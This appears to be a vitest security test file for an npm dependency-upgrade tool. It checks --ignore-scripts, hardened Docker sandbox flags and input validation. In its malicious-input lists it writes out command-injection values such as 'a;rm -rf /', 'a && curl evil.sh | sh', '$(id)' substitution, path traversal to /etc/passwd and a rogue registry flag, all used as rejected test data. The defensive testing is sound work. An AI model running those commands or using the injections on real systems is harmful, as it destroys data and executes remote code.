/**
 * src/rite/upgrade.security.test.ts
 *
 * Security-focused tests for the applyUpgrade hardening:
 *
 *  1. --ignore-scripts is always present in the npm argv, on host and sandbox paths.
 *  2. In sandbox mode, host execa is never called for the upgrade step.
 *  3. Malicious package names and versions are rejected before any exec.
 *  4. The Docker argv produced for an upgrade never contains --privileged or
 *     --network=host, and always carries the .npmrc isolation env vars.
 *
 * All process execution is faked — no Docker or npm required.
 */

import { describe, it, expect, vi, beforeEach } from 'vitest';
import * as fc from 'fast-check';
import type { AutopsyReport, StepResult } from '../autopsy/types.ts';
import type { SandboxRunResult } from '../sandbox/runner.js';
import { buildDockerArgv } from '../sandbox/runner.js';
import { makeSandboxExecutor } from '../sandbox/executor.js';

// ---------------------------------------------------------------------------
// Module-level mocks (must be declared before any dynamic import)
// ---------------------------------------------------------------------------

vi.mock('execa');
vi.mock('../autopsy/install.js');
vi.mock('../autopsy/build.js');
vi.mock('../autopsy/test-runner.js');
vi.mock('../autopsy/detect-stack.js');
vi.mock('node:fs/promises');

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function makeReport(overrides?: Partial<AutopsyReport>): AutopsyReport {
  return {
    repoUrl: 'https://github.com/owner/repo',
    clonedAt: new Date().toISOString(),
    nodeVersion: 'v22.0.0',
    packageManager: 'npm',
    install: { command: 'npm install', exitCode: 1, stdout: '', stderr: 'err', durationMs: 10 },
    build: { command: 'npm run build', exitCode: 1, stdout: '', stderr: 'err', durationMs: 10 },
    dependencyIssues: [],
    lastCommit: { sha: 'abc', date: '2024-01-01T00:00:00Z' },
    repoAgeMonths: 12,
    status: 'install-failed',
    sandboxPath: '/tmp/sandbox',
    ...overrides,
  };
}

function greenStep(): StepResult {
  return { command: 'cmd', exitCode: 0, stdout: 'ok', stderr: '', durationMs: 10 };
}

function failStep(): StepResult {
  return { command: 'cmd', exitCode: 1, stdout: '', stderr: 'fail', durationMs: 10 };
}

function fakeDockerRunner(result: Partial<SandboxRunResult> = {}) {
  return vi.fn(async (_argv: string[], _timeout: number): Promise<SandboxRunResult> => ({
    exitCode: 0,
    stdout: 'ok',
    stderr: '',
    durationMs: 10,
    timedOut: false,
    ...result,
  }));
}

// ---------------------------------------------------------------------------
// 1. --ignore-scripts always present on the HOST path
// ---------------------------------------------------------------------------

describe('host path: --ignore-scripts always present', () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  it('passes --ignore-scripts to execa even when no executor is provided', async () => {
    const { execa } = await import('execa');
    const { detectStack } = await import('../autopsy/detect-stack.js');
    const { runInstall } = await import('../autopsy/install.js');
    const { runBuild } = await import('../autopsy/build.js');
    const { runTests } = await import('../autopsy/test-runner.js');
    const { writeFile } = await import('node:fs/promises');

    vi.mocked(execa).mockResolvedValue({
      exitCode: 0, stdout: '', stderr: '', all: '',
    } as ReturnType<typeof execa> extends Promise<infer T> ? T : never);
    vi.mocked(detectStack).mockResolvedValue({ hasPackageJson: true, packageManager: 'npm', buildScript: 'build', testScript: 'test' });
    vi.mocked(runInstall).mockResolvedValue(greenStep());
    vi.mocked(runBuild).mockResolvedValue(greenStep());
    vi.mocked(runTests).mockResolvedValue(greenStep());
    vi.mocked(writeFile).mockResolvedValue(undefined);

    const { runRite } = await import('./runner.ts');
    const report = makeReport({
      dependencyIssues: [{ name: 'lodash', pinned: '4.0.0', latest: '4.17.21', deprecated: false }],
    });

    await runRite(report); // no executor → host path

    expect(vi.mocked(execa)).toHaveBeenCalled();
    const calls = vi.mocked(execa).mock.calls;
    // Find the npm install call (not any other execa usage)
    const upgradeCall = calls.find(
      ([cmd, args]) => cmd === 'npm' && Array.isArray(args) && args[0] === 'install',
    );
    expect(upgradeCall).toBeDefined();
    const [, args] = upgradeCall!;
    expect(args).toContain('--ignore-scripts');
  });

  it('never includes --ignore-scripts=false or omits it in any host upgrade call', async () => {
    const { execa } = await import('execa');
    const { detectStack } = await import('../autopsy/detect-stack.js');
    const { runInstall } = await import('../autopsy/install.js');
    const { runBuild } = await import('../autopsy/build.js');
    const { runTests } = await import('../autopsy/test-runner.js');
    const { writeFile } = await import('node:fs/promises');

    vi.mocked(execa).mockResolvedValue({ exitCode: 0, stdout: '', stderr: '' } as ReturnType<typeof execa> extends Promise<infer T> ? T : never);
    vi.mocked(detectStack).mockResolvedValue({ hasPackageJson: true, packageManager: 'npm', buildScript: 'build', testScript: 'test' });
    vi.mocked(runInstall).mockResolvedValue(failStep());
    vi.mocked(runBuild).mockResolvedValue(failStep());
    vi.mocked(runTests).mockResolvedValue(undefined);
    vi.mocked(writeFile).mockResolvedValue(undefined);

    const { runRite } = await import('./runner.ts');
    const report = makeReport({
      dependencyIssues: [
        { name: 'react', pinned: '17.0.0', latest: '18.2.0', deprecated: false },
        { name: 'typescript', pinned: '4.0.0', latest: '5.0.0', deprecated: false },
      ],
    });

    await runRite(report, { budget: { maxSteps: 2 } });

    for (const [cmd, args] of vi.mocked(execa).mock.calls) {
      if (cmd === 'npm' && Array.isArray(args) && args[0] === 'install') {
        expect(args).toContain('--ignore-scripts');
        // Explicitly must not contain a negation
        expect(args).not.toContain('--ignore-scripts=false');
      }
    }
  });
});

// ---------------------------------------------------------------------------
// 2. Sandbox mode: host execa never called for the upgrade step
// ---------------------------------------------------------------------------

describe('sandbox mode: host execa never called for upgrade', () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  it('routes the upgrade through executor, never calling host execa', async () => {
    const { execa } = await import('execa');
    const { detectStack } = await import('../autopsy/detect-stack.js');
    const { runInstall } = await import('../autopsy/install.js');
    const { runBuild } = await import('../autopsy/build.js');
    const { runTests } = await import('../autopsy/test-runner.js');
    const { writeFile } = await import('node:fs/promises');

    vi.mocked(detectStack).mockResolvedValue({ hasPackageJson: true, packageManager: 'npm', buildScript: 'build', testScript: 'test' });
    vi.mocked(runInstall).mockResolvedValue(greenStep());
    vi.mocked(runBuild).mockResolvedValue(greenStep());
    vi.mocked(runTests).mockResolvedValue(greenStep());
    vi.mocked(writeFile).mockResolvedValue(undefined);

    // Build a fake executor that records all calls
    const executorCalls: { cmd: string; args: string[] }[] = [];
    const fakeExecutor = vi.fn(async (cmd: string, args: string[], _cwd: string, _timeout: number): Promise<StepResult> => {
      executorCalls.push({ cmd, args });
      return greenStep();
    });

    const { runRite } = await import('./runner.ts');
    const report = makeReport({
      dependencyIssues: [{ name: 'lodash', pinned: '4.0.0', latest: '4.17.21', deprecated: false }],
    });

    await runRite(report, { executor: fakeExecutor });

    // execa must not have been called for any npm install
    const execaInstallCalls = vi.mocked(execa).mock.calls.filter(
      ([cmd, args]) => cmd === 'npm' && Array.isArray(args) && args[0] === 'install',
    );
    expect(execaInstallCalls).toHaveLength(0);

    // The executor must have received the upgrade call
    const upgradeCalls = executorCalls.filter(({ cmd, args }) => cmd === 'npm' && args[0] === 'install');
    expect(upgradeCalls.length).toBeGreaterThan(0);
  });

  it('upgrade call through executor contains --ignore-scripts', async () => {
    const { detectStack } = await import('../autopsy/detect-stack.js');
    const { runInstall } = await import('../autopsy/install.js');
    const { runBuild } = await import('../autopsy/build.js');
    const { runTests } = await import('../autopsy/test-runner.js');
    const { writeFile } = await import('node:fs/promises');

    vi.mocked(detectStack).mockResolvedValue({ hasPackageJson: true, packageManager: 'npm', buildScript: 'build', testScript: 'test' });
    vi.mocked(runInstall).mockResolvedValue(greenStep());
    vi.mocked(runBuild).mockResolvedValue(greenStep());
    vi.mocked(runTests).mockResolvedValue(greenStep());
    vi.mocked(writeFile).mockResolvedValue(undefined);

    const capturedArgs: string[] = [];
    const fakeExecutor = vi.fn(async (cmd: string, args: string[], _cwd: string, _timeout: number): Promise<StepResult> => {
      if (cmd === 'npm' && args[0] === 'install') {
        capturedArgs.push(...args);
      }
      return greenStep();
    });

    const { runRite } = await import('./runner.ts');
    const report = makeReport({
      dependencyIssues: [{ name: 'express', pinned: '4.0.0', latest: '4.18.2', deprecated: false }],
    });

    await runRite(report, { executor: fakeExecutor });

    expect(capturedArgs).toContain('--ignore-scripts');
  });

  it('the sandbox docker argv for an upgrade contains the .npmrc isolation env vars', async () => {
    // Test buildDockerArgv directly for the upgrade phase
    const upgradeArgs = ['npm', 'install', 'lodash@4.17.21', '--save', '--legacy-peer-deps', '--ignore-scripts'];
    const argv = buildDockerArgv({
      repoPath: '/tmp/repo',
      image: 'node:22-slim',
      phase: 'upgrade',
      upgradeArgs,
    });

    expect(argv).toContain('--env=npm_config_userconfig=/nonexistent/user.npmrc');
    expect(argv).toContain('--env=npm_config_globalconfig=/nonexistent/global.npmrc');
  });

  it('the sandbox docker argv for an upgrade uses --network=bridge (registry access)', async () => {
    const upgradeArgs = ['npm', 'install', 'lodash@4.17.21', '--save', '--legacy-peer-deps', '--ignore-scripts'];
    const argv = buildDockerArgv({
      repoPath: '/tmp/repo',
      image: 'node:22-slim',
      phase: 'upgrade',
      upgradeArgs,
    });

    expect(argv).toContain('--network=bridge');
    expect(argv).not.toContain('--network=none');
    expect(argv).not.toContain('--network=host');
  });

  it('upgrade argv passes through to docker via the sandbox executor', async () => {
    const dockerRunner = fakeDockerRunner();
    const executor = makeSandboxExecutor('node:22-slim', dockerRunner);

    // Call executor as applyUpgrade would in sandbox mode
    await executor(
      'npm',
      ['install', 'lodash@4.17.21', '--save', '--legacy-peer-deps', '--ignore-scripts'],
      '/tmp/repo',
      120_000,
    );

    expect(dockerRunner).toHaveBeenCalledOnce();
    const [argv] = dockerRunner.mock.calls[0] as [string[], number];

    // Phase should be upgrade → bridge network
    expect(argv).toContain('--network=bridge');
    // Hardened flags still present
    expect(argv).toContain('--cap-drop=ALL');
    expect(argv).toContain('--security-opt=no-new-privileges');
    expect(argv).toContain('--read-only');
    expect(argv).toContain('--user=1001:1001');
    // .npmrc isolation
    expect(argv).toContain('--env=npm_config_userconfig=/nonexistent/user.npmrc');
    expect(argv).toContain('--env=npm_config_globalconfig=/nonexistent/global.npmrc');
    // The actual npm command is passed inside the container
    expect(argv).toContain('lodash@4.17.21');
    expect(argv).toContain('--ignore-scripts');
  });
});

// ---------------------------------------------------------------------------
// 3. Input validation: malicious package names and versions are rejected
// ---------------------------------------------------------------------------

describe('input validation: malicious inputs rejected', () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  const maliciousPackages = [
    '--registry=https://evil.example.com',
    '-r',
    '--save-dev',
    'a;rm -rf /',
    'a && curl evil.sh | sh',
    'a`whoami`',
    'a$(id)',
    '../../../etc/passwd',
    'LODASH',                    // uppercase not allowed in npm package names
    'lodash version',            // space
    '',                          // empty
  ];

  const maliciousVersions = [
    '1.0.0 --registry=https://evil.example.com',
    '1.0.0; rm -rf /',
    '1 0 0',                     // spaces
    '',                          // empty
    'latest',                    // tag, not semver
    '^1.0.0',                    // range, not semver
    '>=1.0.0',                   // range
    '../../../etc',
  ];

  for (const pkg of maliciousPackages) {
    it(`rejects malicious package name: ${JSON.stringify(pkg)}`, async () => {
      const { execa } = await import('execa');
      const { detectStack } = await import('../autopsy/detect-stack.js');
      const { runInstall } = await import('../autopsy/install.js');
      const { runBuild } = await import('../autopsy/build.js');
      const { runTests } = await import('../autopsy/test-runner.js');
      const { writeFile } = await import('node:fs/promises');

      vi.mocked(execa).mockResolvedValue({ exitCode: 0, stdout: '', stderr: '' } as ReturnType<typeof execa> extends Promise<infer T> ? T : never);
      vi.mocked(detectStack).mockResolvedValue({ hasPackageJson: true, packageManager: 'npm', buildScript: 'build', testScript: 'test' });
      vi.mocked(runInstall).mockResolvedValue(failStep());
      vi.mocked(runBuild).mockResolvedValue(failStep());
      vi.mocked(runTests).mockResolvedValue(undefined);
      vi.mocked(writeFile).mockResolvedValue(undefined);

      const { runRite } = await import('./runner.ts');
      const report = makeReport({
        dependencyIssues: [{ name: pkg, pinned: '1.0.0', latest: '2.0.0', deprecated: false }],
      });

      const result = await runRite(report, { budget: { maxSteps: 1 } });

      // The step should be executed (attempted) but marked as errored, not timedOut
      // and critically, execa must NOT have been called with the malicious name
      const upgradeCalls = vi.mocked(execa).mock.calls.filter(
        ([cmd, args]) => cmd === 'npm' && Array.isArray(args) && args[0] === 'install',
      );
      expect(upgradeCalls).toHaveLength(0);

      // Result should show something failed (the validation error propagates as step error)
      expect(result.stepsExecuted).toHaveLength(1);
      expect(result.stepsExecuted[0]!.timedOut).toBe(false);
    });
  }

  for (const version of maliciousVersions) {
    it(`rejects malicious version: ${JSON.stringify(version)}`, async () => {
      const { execa } = await import('execa');
      const { detectStack } = await import('../autopsy/detect-stack.js');
      const { runInstall } = await import('../autopsy/install.js');
      const { runBuild } = await import('../autopsy/build.js');
      const { runTests } = await import('../autopsy/test-runner.js');
      const { writeFile } = await import('node:fs/promises');

      vi.mocked(execa).mockResolvedValue({ exitCode: 0, stdout: '', stderr: '' } as ReturnType<typeof execa> extends Promise<infer T> ? T : never);
      vi.mocked(detectStack).mockResolvedValue({ hasPackageJson: true, packageManager: 'npm', buildScript: 'build', testScript: 'test' });
      vi.mocked(runInstall).mockResolvedValue(failStep());
      vi.mocked(runBuild).mockResolvedValue(failStep());
      vi.mocked(runTests).mockResolvedValue(undefined);
      vi.mocked(writeFile).mockResolvedValue(undefined);

      const { runRite } = await import('./runner.ts');
      const report = makeReport({
        dependencyIssues: [{ name: 'lodash', pinned: '1.0.0', latest: version, deprecated: false }],
      });

      await runRite(report, { budget: { maxSteps: 1 } });

      // The malicious 'latest' must never reach a command line. Tier 1 (a ^N range derived from the
      // pinned version) is allowed because it never uses the untrusted value.
      const upgradeCalls = vi.mocked(execa).mock.calls.filter(
        ([cmd, args]) => cmd === 'npm' && Array.isArray(args) && args[0] === 'install',
      );
      for (const [, args] of upgradeCalls) {
        for (const a of args as string[]) expect(a).toMatch(/^[@A-Za-z0-9._\/^~=-]+$/);
        if (version !== '') expect((args as string[]).join(' ')).not.toContain(version);
      }
    });
  }
});

// ---------------------------------------------------------------------------
// 4. Property-based: upgrade docker argv never includes --privileged or network=host
// ---------------------------------------------------------------------------

describe('property-based: upgrade docker argv security invariants', () => {
  /**
   * Arbitrary valid npm package name: lowercase alphanumeric with optional scope.
   * Matches the VALID_PACKAGE_NAME regex in runner.ts.
   */
  const validPackageNameArb = fc.oneof(
    fc.stringMatching(/^[a-z]([a-z0-9._-]{0,9}[a-z0-9])?$/),
    fc.tuple(
      fc.stringMatching(/^[a-z]([a-z0-9._-]{0,9}[a-z0-9])?$/),
      fc.stringMatching(/^[a-z]([a-z0-9._-]{0,9}[a-z0-9])?$/),
    ).map(([scope, name]) => `@${scope}/${name}`),
  );

  /**
   * Arbitrary valid semver: major.minor.patch with optional pre-release.
   * Matches the VALID_SEMVER regex in runner.ts.
   */
  const validSemverArb = fc
    .tuple(
      fc.integer({ min: 0, max: 99 }),
      fc.integer({ min: 0, max: 99 }),
      fc.integer({ min: 0, max: 99 }),
    )
    .map(([major, minor, patch]) => `${major}.${minor}.${patch}`);

  it('never includes --privileged in upgrade argv', () => {
    fc.assert(
      fc.property(validPackageNameArb, validSemverArb, (pkg, ver) => {
        const upgradeArgs = ['npm', 'install', `${pkg}@${ver}`, '--save', '--legacy-peer-deps', '--ignore-scripts'];
        const argv = buildDockerArgv({
          repoPath: '/tmp/repo',
          image: 'node:22-slim',
          phase: 'upgrade',
          upgradeArgs,
        });
        expect(argv).not.toContain('--privileged');
        expect(argv.some((a) => a.startsWith('--privileged'))).toBe(false);
      }),
    );
  });

  it('never includes --network=host in upgrade argv', () => {
    fc.assert(
      fc.property(validPackageNameArb, validSemverArb, (pkg, ver) => {
        const upgradeArgs = ['npm', 'install', `${pkg}@${ver}`, '--save', '--legacy-peer-deps', '--ignore-scripts'];
        const argv = buildDockerArgv({
          repoPath: '/tmp/repo',
          image: 'node:22-slim',
          phase: 'upgrade',
          upgradeArgs,
        });
        expect(argv).not.toContain('--network=host');
        const netFlag = argv.find((a) => a.startsWith('--network='));
        if (netFlag) {
          expect(netFlag).not.toBe('--network=host');
        }
      }),
    );
  });

  it('always includes .npmrc isolation env vars in upgrade argv', () => {
    fc.assert(
      fc.property(validPackageNameArb, validSemverArb, (pkg, ver) => {
        const upgradeArgs = ['npm', 'install', `${pkg}@${ver}`, '--save', '--legacy-peer-deps', '--ignore-scripts'];
        const argv = buildDockerArgv({
          repoPath: '/tmp/repo',
          image: 'node:22-slim',
          phase: 'upgrade',
          upgradeArgs,
        });
        expect(argv).toContain('--env=npm_config_userconfig=/nonexistent/user.npmrc');
        expect(argv).toContain('--env=npm_config_globalconfig=/nonexistent/global.npmrc');
      }),
    );
  });

  it('always uses bridge network for upgrade phase (registry access)', () => {
    fc.assert(
      fc.property(validPackageNameArb, validSemverArb, (pkg, ver) => {
        const upgradeArgs = ['npm', 'install', `${pkg}@${ver}`, '--save', '--legacy-peer-deps', '--ignore-scripts'];
        const argv = buildDockerArgv({
          repoPath: '/tmp/repo',
          image: 'node:22-slim',
          phase: 'upgrade',
          upgradeArgs,
        });
        expect(argv).toContain('--network=bridge');
      }),
    );
  });

  it('always includes all hardened flags in upgrade argv', () => {
    fc.assert(
      fc.property(validPackageNameArb, validSemverArb, (pkg, ver) => {
        const upgradeArgs = ['npm', 'install', `${pkg}@${ver}`, '--save', '--legacy-peer-deps', '--ignore-scripts'];
        const argv = buildDockerArgv({
          repoPath: '/tmp/repo',
          image: 'node:22-slim',
          phase: 'upgrade',
          upgradeArgs,
        });
        expect(argv).toContain('--cap-drop=ALL');
        expect(argv).toContain('--security-opt=no-new-privileges');
        expect(argv).toContain('--read-only');
        expect(argv).toContain('--user=1001:1001');
      }),
    );
  });
});

// ---------------------------------------------------------------------------
// 5. buildDockerArgv: upgrade phase throws when upgradeArgs missing or lacks --ignore-scripts
// ---------------------------------------------------------------------------

describe('buildDockerArgv upgrade phase validation', () => {
  it('throws when phase is upgrade but upgradeArgs is not provided', () => {
    expect(() =>
      buildDockerArgv({
        repoPath: '/tmp/repo',
        image: 'node:22-slim',
        phase: 'upgrade',
      }),
    ).toThrow(/upgradeArgs must be provided/);
  });

  it('throws when upgradeArgs is empty', () => {
    expect(() =>
      buildDockerArgv({
        repoPath: '/tmp/repo',
        image: 'node:22-slim',
        phase: 'upgrade',
        upgradeArgs: [],
      }),
    ).toThrow(/upgradeArgs must be provided/);
  });

  it('throws when upgradeArgs does not contain --ignore-scripts', () => {
    expect(() =>
      buildDockerArgv({
        repoPath: '/tmp/repo',
        image: 'node:22-slim',
        phase: 'upgrade',
        upgradeArgs: ['npm', 'install', 'lodash@4.17.21', '--save', '--legacy-peer-deps'],
      }),
    ).toThrow(/--ignore-scripts/);
  });

  it('succeeds when upgradeArgs contains --ignore-scripts', () => {
    expect(() =>
      buildDockerArgv({
        repoPath: '/tmp/repo',
        image: 'node:22-slim',
        phase: 'upgrade',
        upgradeArgs: ['npm', 'install', 'lodash@4.17.21', '--save', '--legacy-peer-deps', '--ignore-scripts'],
      }),
    ).not.toThrow();
  });
});
